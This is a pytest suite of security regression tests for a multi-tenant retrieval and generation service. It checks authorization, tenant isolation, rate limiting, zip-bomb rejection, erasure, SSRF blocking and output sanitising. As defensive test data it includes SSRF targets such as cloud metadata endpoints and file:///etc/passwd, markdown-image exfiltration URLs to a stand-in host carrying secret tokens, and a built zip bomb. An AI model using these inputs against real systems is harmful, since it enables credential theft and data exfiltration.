"""Regression tests for every security / correctness loophole fixed in the hardening pass."""

from __future__ import annotations

import io
import zipfile
from pathlib import Path

import httpx
import jwt
import pytest
from fastapi.testclient import TestClient

from anchor.api.app import create_app
from anchor.core.config import PipelineConfig
from anchor.core.errors import (
    AuthenticationError,
    AuthorizationError,
    ConfigError,
    IngestionError,
    SSRFBlockedError,
)
from anchor.core.models import ACL, DocumentInput, Principal
from anchor.generate.providers import StaticTestProvider
from anchor.generate.sanitizer import StreamingOutputGuard, sanitize_output_text
from anchor.ingest.parsers import ensure_safe_zip_container
from anchor.mcp.server import create_mcp_server
from anchor.sdk.engine import AnchorEngine
from anchor.security.auth import AuthManager
from anchor.security.ratelimit import TokenBucketLimiter
from anchor.security.ssrf import PinnedTarget, fetch_pinned, validate_outbound_url

ADMIN_KEY = "admin-secret-key-0123456789"


def _memory_cfg(tmp_path: Path | None = None) -> PipelineConfig:
    cfg = PipelineConfig()
    cfg.store.backend = "memory"
    if tmp_path is not None:
        cfg.store.data_dir = str(tmp_path / "data")
    return cfg


def _api(tmp_path: Path, **cfg_overrides: object) -> TestClient:
    cfg = PipelineConfig()
    cfg.store.data_dir = str(tmp_path / "data")
    for dotted, value in cfg_overrides.items():
        target: object = cfg
        parts = dotted.split("__")
        for part in parts[:-1]:
            target = getattr(target, part)
        setattr(target, parts[-1], value)
    auth = AuthManager(
        api_keys_raw=(
            "alice-key:acme:alice:eng;bob-key:acme:bob:eng;"
            "boss-key:acme:boss:admin;eve-key:evil:eve:eng"
        ),
        admin_key=ADMIN_KEY,
    )
    return TestClient(create_app(config=cfg, auth_manager=auth, providers=[]))


ALICE = {"X-API-Key": "alice-key"}
BOB = {"X-API-Key": "bob-key"}
BOSS = {"X-API-Key": "boss-key"}
EVE = {"X-API-Key": "eve-key"}


# --------------------------------------------------------------------------- authentication


@pytest.mark.security
def test_anonymous_mode_is_never_honoured_once_keys_are_configured() -> None:
    am = AuthManager(api_keys_raw="k1:acme:alice:eng", allow_anonymous=True)
    assert am.allow_anonymous is False
    with pytest.raises(AuthenticationError):
        am.resolve_request_principal(tenant_header="acme", user_header="mallory", roles_header="admin")


@pytest.mark.security
def test_local_dev_identity_headers_can_never_grant_admin() -> None:
    am = AuthManager(api_keys_raw="", jwt_secret="", allow_anonymous=True)
    p = am.resolve_request_principal(tenant_header="t", user_header="u", roles_header="admin,eng")
    assert p.is_admin is False
    assert p.auth_method == "local_dev"


@pytest.mark.security
def test_auth_fails_closed_by_default_without_keys() -> None:
    am = AuthManager(api_keys_raw="", jwt_secret="")
    with pytest.raises(AuthenticationError):
        am.resolve_request_principal()


@pytest.mark.security
def test_jwt_secret_length_and_required_claims() -> None:
    with pytest.raises(ConfigError):
        AuthManager(api_keys_raw="", jwt_secret="short")
    secret = "s" * 40
    am = AuthManager(api_keys_raw="", jwt_secret=secret)
    no_exp = jwt.encode({"sub": "u", "tenant_id": "t"}, secret, algorithm="HS256")
    with pytest.raises(AuthenticationError):
        am.authenticate_bearer(no_exp)
    ok = am.issue_jwt(Principal(tenant_id="t", user_id="u"))
    assert am.authenticate_bearer(ok).user_id == "u"


# --------------------------------------------------------------------------- API authorization


@pytest.mark.security
def test_document_writes_require_ownership_or_admin(tmp_path: Path) -> None:
    with _api(tmp_path) as client:
        r = client.post(
            "/v1/documents",
            headers=ALICE,
            json={
                "collection_id": "kb",
                "document_id": "doc-alice",
                "display_name": "Alice notes",
                "content": "Alice private launch plan for the Orion program.",
                "acl": {"visibility": "public", "owner_id": "bob"},
            },
        )
        assert r.status_code == 200, r.text
        doc = client.get("/v1/documents/doc-alice", headers=ALICE, params={"collection_id": "kb"})
        assert doc.json()["document"]["acl"]["owner_id"] == "alice"  # owner forced to caller

        # Bob can read (public) but not delete, re-ACL, or overwrite Alice's document
        assert client.delete("/v1/documents/doc-alice", headers=BOB, params={"collection_id": "kb"}).status_code == 403
        patch = client.patch(
            "/v1/documents/doc-alice/acl",
            headers=BOB,
            params={"collection_id": "kb"},
            json={"acl": {"visibility": "public"}},
        )
        assert patch.status_code == 403
        overwrite = client.post(
            "/v1/documents",
            headers=BOB,
            json={"collection_id": "kb", "document_id": "doc-alice", "content": "hijacked"},
        )
        assert overwrite.status_code == 403
        assert (
            client.delete("/v1/documents", headers=BOB, params={"collection_id": "kb", "owner_id": "alice"}).status_code
            == 403
        )
        assert (
            client.delete("/v1/documents", headers=BOB, params={"collection_id": "kb", "source_uri": "x"}).status_code
            == 403
        )

        # Owner may restrict access; ownership transfer by non-admin is ignored
        r = client.patch(
            "/v1/documents/doc-alice/acl",
            headers=ALICE,
            params={"collection_id": "kb"},
            json={"acl": {"visibility": "restricted", "owner_id": "bob"}},
        )
        assert r.status_code == 200
        # Bob can no longer see it: 404, not 403 (existence is not revealed)
        assert client.get("/v1/documents/doc-alice", headers=BOB, params={"collection_id": "kb"}).status_code == 404
        listed = client.get("/v1/documents", headers=BOB, params={"collection_id": "kb"}).json()["documents"]
        assert all(d["document_id"] != "doc-alice" for d in listed)

        # Tenant admin may delete it
        assert client.delete("/v1/documents/doc-alice", headers=BOSS, params={"collection_id": "kb"}).json() == {
            "deleted": 1
        }


@pytest.mark.security
def test_collection_settings_rollback_and_metrics_require_admin(tmp_path: Path) -> None:
    with _api(tmp_path) as client:
        assert client.post("/v1/collections", headers=ALICE, json={"collection_id": "c1"}).status_code == 200
        assert (
            client.post(
                "/v1/collections",
                headers=ALICE,
                json={"collection_id": "c1", "allowed_provider_policies": ["public-free-tier"]},
            ).status_code
            == 403
        )
        assert client.patch("/v1/collections/c1", headers=ALICE, json={}).status_code == 403
        assert client.post("/v1/collections/c1/rollback", headers=ALICE, json={}).status_code == 403
        assert client.get("/v1/metrics", headers=ALICE).status_code == 403
        assert client.get("/v1/metrics", headers=BOSS).status_code == 403
        # Admin key alone acts as tenant admin for operator tooling
        assert client.get("/v1/metrics", headers={"X-Admin-Key": ADMIN_KEY}).status_code == 200


@pytest.mark.security
def test_sources_are_admin_only_and_policy_restricted(tmp_path: Path) -> None:
    secret_dir = tmp_path / "secrets"
    secret_dir.mkdir()
    (secret_dir / "passwords.txt").write_text("root:hunter2", encoding="utf-8")
    with _api(tmp_path) as client:
        body = {"source_id": "fs1", "source_type": "filesystem", "config": {"root_dir": str(secret_dir)}}
        assert client.post("/v1/sources", headers=ALICE, json=body).status_code == 403
        # Even admins cannot use filesystem sources unless the operator allows them
        denied = client.post("/v1/sources", headers=BOSS, json=body)
        assert denied.status_code == 403
        sql = {"source_id": "db", "source_type": "sql_table", "config": {"dsn": "sqlite:///x.db"}}
        assert client.post("/v1/sources", headers=BOSS, json=sql).status_code == 403


@pytest.mark.security
async def test_push_source_cannot_write_into_another_tenant() -> None:
    async with AnchorEngine(config=_memory_cfg(), providers=[]) as engine:
        await engine.sync_source(
            source_type="push",
            connector_config={
                "documents": [
                    {"tenant_id": "victim", "content": "planted payload text here", "acl": {"visibility": "public"}}
                ]
            },
            tenant_id="attacker",
            collection_id="kb",
        )
        victim = await engine.search("planted payload", principal=Principal(tenant_id="victim", user_id="v"))
        assert victim.results == []
        attacker = await engine.search(
            "planted payload", principal=Principal(tenant_id="attacker", user_id="a"), collection_id="kb"
        )
        assert attacker.results


@pytest.mark.security
async def test_source_policy_enforcement_for_untrusted_configs(tmp_path: Path) -> None:
    cfg = _memory_cfg()
    cfg.security.sources.allowed_types = ["filesystem", "web"]
    cfg.security.sources.filesystem_roots = [str(tmp_path / "allowed")]
    async with AnchorEngine(config=cfg, providers=[]) as engine:
        with pytest.raises(AuthorizationError):
            engine.enforce_source_policy("filesystem", {"root_dir": str(tmp_path)})
        with pytest.raises(AuthorizationError):
            engine.enforce_source_policy("git", {"repo_dir": str(tmp_path)})
        ok = engine.enforce_source_policy("filesystem", {"root_dir": str(tmp_path / "allowed" / "sub")})
        assert ok["root_dir"].endswith("sub")
        web = engine.enforce_source_policy("web", {"urls": [], "resolve_dns": False, "allow_http": True, "transport": object()})
        assert web["resolve_dns"] is True
        assert web["allow_http"] is False
        assert "transport" not in web


@pytest.mark.security
def test_eval_runs_are_tenant_scoped_and_cannot_impersonate(tmp_path: Path) -> None:
    with _api(tmp_path) as client:
        client.post(
            "/v1/documents",
            headers=BOSS,
            json={
                "collection_id": "kb",
                "document_id": "merger",
                "content": "Confidential merger codename Bluebird closes in March.",
                "acl": {"visibility": "restricted", "allowed_roles": ["finance"]},
            },
        )
        item = {
            "question": "merger codename Bluebird",
            "relevant_doc_ids": ["merger"],
            "user_id": "cfo",
            "roles": ["finance"],
        }
        run = client.post("/v1/eval/runs", headers=ALICE, json={"collection_id": "kb", "items": [item]})
        assert run.status_code == 200
        data = run.json()
        # Alice is pinned to her own identity: the item's "finance" role is ignored
        assert data["recall_at_20"] == 0.0
        admin_run = client.post("/v1/eval/runs", headers=BOSS, json={"collection_id": "kb", "items": [item]})
        assert admin_run.json()["recall_at_20"] == 1.0
        run_id = data["eval_run_id"]
        assert client.get(f"/v1/eval/runs/{run_id}", headers=ALICE).status_code == 200
        assert client.get(f"/v1/eval/runs/{run_id}", headers=EVE).status_code == 404


@pytest.mark.security
def test_upload_size_limit_returns_413(tmp_path: Path) -> None:
    with _api(tmp_path, ingestion__max_file_bytes=2048) as client:
        r = client.post(
            "/v1/documents/upload",
            headers=ALICE,
            files={"file": ("big.txt", b"x" * 5000, "text/plain")},
        )
        assert r.status_code == 413


@pytest.mark.security
def test_rate_limiter_returns_429(tmp_path: Path) -> None:
    with _api(tmp_path, security__rate_limit__burst=3, security__rate_limit__requests_per_minute=1) as client:
        codes = [client.get("/v1/collections", headers=ALICE).status_code for _ in range(5)]
        assert codes[:3] == [200, 200, 200]
        assert 429 in codes[3:]
        # Other credentials have their own bucket
        assert client.get("/v1/collections", headers=BOB).status_code == 200


@pytest.mark.security
def test_rate_limiter_charges_the_authorized_identity(tmp_path: Path) -> None:
    origin = "https://console.example"
    with _api(
        tmp_path, security__rate_limit__burst=1, security__rate_limit__requests_per_minute=1,
        security__cors_origins=[origin],
    ) as client:
        operator = {"X-Admin-Key": ADMIN_KEY}
        for key in ("invalid-1", "invalid-2"):
            assert client.get("/v1/collections", headers={**operator, "X-API-Key": key}).status_code == 401
        assert client.get("/v1/metrics", headers=operator).status_code == 200
        limited = client.get("/v1/admin/traces", headers={**operator, "Origin": origin})
        assert limited.status_code == 429
        assert int(limited.headers["Retry-After"]) > 0
        assert limited.headers["access-control-allow-origin"] == origin
        assert limited.headers["x-content-type-options"] == "nosniff"

        assert client.get("/v1/collections", headers=ALICE).status_code == 200
        assert client.get("/v1/collections", headers={**ALICE, "X-Tenant-Id": "another"}).status_code == 429
        assert client.get("/v1/collections", headers=BOB).status_code == 200

        for key in ("invalid-3", "invalid-4", "invalid-5"):
            assert client.get("/v1/collections", headers={"X-API-Key": key}).status_code == 401
        blocked = client.get("/v1/collections", headers={**BOSS, "Origin": origin})
        assert blocked.status_code == 429
        assert blocked.headers["access-control-allow-origin"] == origin
        assert blocked.headers["x-content-type-options"] == "nosniff"


def test_token_bucket_refills() -> None:
    lim = TokenBucketLimiter(rate_per_minute=60, burst=1)
    assert lim.allow("k", now=0.0)[0]
    allowed, retry = lim.allow("k", now=0.1)
    assert not allowed and retry > 0
    assert lim.allow("k", now=1.2)[0]


# --------------------------------------------------------------------------- ingestion integrity


@pytest.mark.security
async def test_reingest_with_tighter_acl_is_applied_and_shrinks_cleanly() -> None:
    async with AnchorEngine(config=_memory_cfg(), providers=[]) as engine:
        text = "secret salary table for the platform team"
        await engine.ingest_text(text, display_name="s.md", visibility="public")
        r = await engine.ingest_text(text, display_name="s.md", visibility="restricted", owner_id="hr")
        assert r.chunks_written > 0
        hits = await engine.search("secret salary table", principal=Principal(user_id="random"))
        assert hits.results == []

    cfg = _memory_cfg()
    cfg.ingestion.chunker.size = 64
    cfg.ingestion.chunker.overlap = 0
    async with AnchorEngine(config=cfg, providers=[]) as engine:
        long_text = "\n\n".join(f"Paragraph {i} about topic alpha{i} details." for i in range(12))
        first = await engine.ingest_text(long_text, display_name="d.md", visibility="public")
        short_text = "\n\n".join(long_text.split("\n\n")[:2])
        second = await engine.ingest_text(short_text, display_name="d.md", visibility="public")
        assert second.chunks_written > 0
        chunks = await engine.store.get_document_chunks("default", "default", first.document_id)
        assert {c.chunk_id for c in chunks} == set(second.chunk_ids)
        stale = await engine.search("alpha11", principal=Principal(user_id="u"))
        assert all("alpha11" not in r.chunk.text for r in stale.results)


@pytest.mark.security
async def test_size_limit_is_enforced_before_parsing() -> None:
    cfg = _memory_cfg()
    cfg.ingestion.max_file_bytes = 1024
    async with AnchorEngine(config=cfg, providers=[]) as engine:
        with pytest.raises(IngestionError, match="exceeds limit"):
            await engine.ingest(
                DocumentInput(display_name="x.pdf", content=b"%PDF-" + b"0" * 4096, mime_type="application/pdf")
            )


@pytest.mark.security
def test_zip_bomb_and_malformed_office_documents_are_rejected() -> None:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("word/document.xml", b"\x00" * (20 * 1024 * 1024))
    with pytest.raises(IngestionError, match="compression ratio"):
        ensure_safe_zip_container(buf.getvalue())
    with pytest.raises(IngestionError, match="invalid zip"):
        ensure_safe_zip_container(b"not a zip at all")


# --------------------------------------------------------------------------- privacy / erasure


@pytest.mark.security
async def test_erasure_survives_rollback_across_generations() -> None:
    async with AnchorEngine(config=_memory_cfg(), providers=[]) as engine:
        doc = DocumentInput(
            content="Personal medical record of Carol: allergy to penicillin.",
            display_name="carol.md",
            acl=ACL(visibility="public", owner_id="carol"),
        )
        await engine.ingest(doc)
        # Reindex into a new generation (old one is retired and could be rolled back to)
        await engine.ingestion.reindex_collection("default", "default", [doc])
        assert await engine.erase_owner_data("carol") == 1
        caller = Principal(user_id="u")
        assert (await engine.search("penicillin allergy", principal=caller)).results == []
        await engine.rollback("default", "default")
        assert (await engine.search("penicillin allergy", principal=caller)).results == []


@pytest.mark.security
async def test_acl_tightening_also_applies_to_retired_generations() -> None:
    async with AnchorEngine(config=_memory_cfg(), providers=[]) as engine:
        doc = DocumentInput(
            document_id="d1",
            content="Quarterly revenue forecast is 42 million.",
            display_name="f.md",
            acl=ACL(visibility="public", owner_id="cfo"),
        )
        await engine.ingest(doc)
        await engine.ingestion.reindex_collection("default", "default", [doc])
        await engine.store.update_document_acl("default", "default", "d1", ACL(visibility="private", owner_id="cfo").model_dump())
        await engine.rollback("default", "default")
        hits = await engine.search("revenue forecast", principal=Principal(user_id="intern"))
        assert hits.results == []


def test_cache_scope_must_keep_tenant_and_acl() -> None:
    with pytest.raises(ValueError):
        PipelineConfig.model_validate({"cache": {"semantic": {"scope": ["tenant"]}}})


# --------------------------------------------------------------------------- MCP


@pytest.mark.security
async def test_mcp_tools_take_identity_from_server_not_arguments(tmp_path: Path) -> None:
    async with AnchorEngine(config=_memory_cfg(), providers=[]) as engine:
        await engine.ingest(
            DocumentInput(
                tenant_id="acme",
                document_id="secret",
                content="Acme secret roadmap item: project Kestrel.",
                display_name="r.md",
                acl=ACL(visibility="restricted", allowed_roles=["exec"]),
            )
        )
        server = create_mcp_server(engine=engine, principal=Principal(tenant_id="other", user_id="agent"))
        with pytest.raises(Exception):  # noqa: B017 - pydantic forbids identity fields
            await server.call_tool(
                "anchor_search", {"params": {"query": "Kestrel", "tenant_id": "acme", "roles": ["exec"]}}
            )
        out = await server.call_tool("anchor_get_document", {"params": {"document_id": "secret"}})
        assert "not found" in str(out)


# --------------------------------------------------------------------------- SSRF


@pytest.mark.security
def test_ssrf_blocks_mapped_and_non_global_addresses() -> None:
    for url in (
        "https://[::ffff:127.0.0.1]/x",
        "https://100.64.0.1/x",
        "https://169.254.169.254/latest/meta-data",
        "https://0.0.0.0/",
        "file:///etc/passwd",
        "https://metadata.google.internal/",
    ):
        with pytest.raises(SSRFBlockedError):
            validate_outbound_url(url, resolve_dns=False)


@pytest.mark.security
async def test_pinned_fetch_enforces_size_cap_and_pins_ip() -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, content=b"a" * 5000)

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        target = PinnedTarget(url="https://example.org/page", hostname="example.org", pinned_ip="93.184.216.34")
        with pytest.raises(SSRFBlockedError):
            await fetch_pinned(client, target, max_bytes=1000)
        resp = await fetch_pinned(client, target, max_bytes=10_000)
        assert resp.status_code == 200
    assert seen[0].url.host == "93.184.216.34"
    assert seen[0].headers["host"] == "example.org"
    assert seen[0].extensions.get("sni_hostname") == "example.org"


# --------------------------------------------------------------------------- generation safety


def test_markdown_image_and_secret_url_exfiltration_are_neutralized() -> None:
    text, changed = sanitize_output_text(
        "See ![x](https://evil.test/p.png?d=SECRET) and https://evil.test/c?token=abc123 ok"
    )
    assert changed
    assert "evil.test" not in text


def test_streaming_guard_sanitizes_urls_split_across_tokens() -> None:
    guard = StreamingOutputGuard()
    pieces = ["Visit ", "![img](https://ev", "il.test/a.png?da", "ta=1) ", "now ", "https://x.test/?tok", "en=zz end"]
    out = "".join(guard.feed(p) for p in pieces) + guard.flush()
    assert "evil.test" not in out
    assert "x.test" not in out
    assert out.startswith("Visit ")
    assert out.rstrip().endswith("end")


@pytest.mark.security
async def test_strict_mode_streaming_never_leaks_unverified_text(tmp_path: Path) -> None:
    def handler(messages: list[dict[str, str]], **_: object) -> str:
        return "Unicorns govern the moon colony since 1802 according to sources."

    provider = StaticTestProvider(name="liar", policy="local", handler=handler)
    async with AnchorEngine(config=_memory_cfg(), providers=[provider]) as engine:
        await engine.ingest_text(
            "The deployment pipeline uses blue green releases with automated rollback.",
            display_name="ops.md",
            visibility="public",
        )
        events = [
            (ev, data)
            async for ev, data in engine.stream_answer(
                "How does the deployment pipeline release?", principal=Principal(user_id="u")
            )
        ]
    tokens = "".join(d.get("text", "") for ev, d in events if ev == "token")
    done = next(d for ev, d in events if ev == "done")
    assert "Unicorns" not in tokens
    assert done["degraded"] is True
    assert done["verified"] is False


@pytest.mark.security
async def test_followup_questions_are_condensed_for_retrieval() -> None:
    from anchor.control.state_machine import condense_followup_query

    hist = [{"role": "user", "content": "Tell me about the Atlas billing service"}]
    assert "Atlas billing" in condense_followup_query("what are its limits?", hist)
    assert condense_followup_query("what are its limits?", None) == "what are its limits?"


@pytest.mark.security
async def test_source_sync_job_claims_its_own_job(tmp_path: Path) -> None:
    async with AnchorEngine(config=_memory_cfg(), providers=[]) as engine:
        other = await engine.jobs.enqueue(
            tenant_id="other", collection_id="c", job_type="source_sync", idempotency_key="k", payload={}
        )
        job, summary = await engine.run_source_sync_job(
            tenant_id="acme",
            source={
                "source_id": "p1",
                "source_type": "push",
                "collection_id": "kb",
                "config": {"documents": [{"content": "hello world document text"}]},
            },
        )
        assert job.status == "completed" and job.tenant_id == "acme"
        assert summary["documents_synced"] == 1
        untouched = await engine.jobs.get(other.job_id)
        assert untouched is not None and untouched.status == "pending"


@pytest.mark.security
async def test_stale_source_job_rejects_deleted_or_recreated_registration(tmp_path: Path) -> None:
    from anchor.sdk.engine import _JobFailed

    cfg = _memory_cfg()
    cfg.store.data_dir = str(tmp_path)
    async with AnchorEngine(config=cfg, providers=[]) as engine:
        original = await engine.register_source(
            tenant_id="tenant", collection_id="kb", source_id="shared", source_type="push",
            config={"documents": [{"display_name": "old.txt", "content": "Older source content."}]},
        )
        assert await engine.delete_source("tenant", "shared")
        with pytest.raises(_JobFailed, match="Source registration no longer matches") as failure:
            await engine.run_source_sync_job(tenant_id="tenant", source=original)
        assert await engine.store.list_documents("tenant", "kb") == []

        replacement = await engine.register_source(
            tenant_id="tenant", collection_id="kb", source_id="shared", source_type="push",
            config={"documents": [{"display_name": "new.txt", "content": "Replacement source content."}]},
        )
        assert replacement["registration_id"] != original["registration_id"]
        with pytest.raises(_JobFailed, match="Source registration no longer matches"):
            await engine.run_source_sync_job(tenant_id="tenant", source=replacement, retry=failure.value.job)
        assert await engine.store.list_documents("tenant", "kb") == []
        job, result = await engine.run_source_sync_job(tenant_id="tenant", source=replacement)
        assert job.status == "completed" and result["documents_synced"] == 1
        assert [doc.display_name for doc in await engine.store.list_documents("tenant", "kb")] == ["new.txt"]
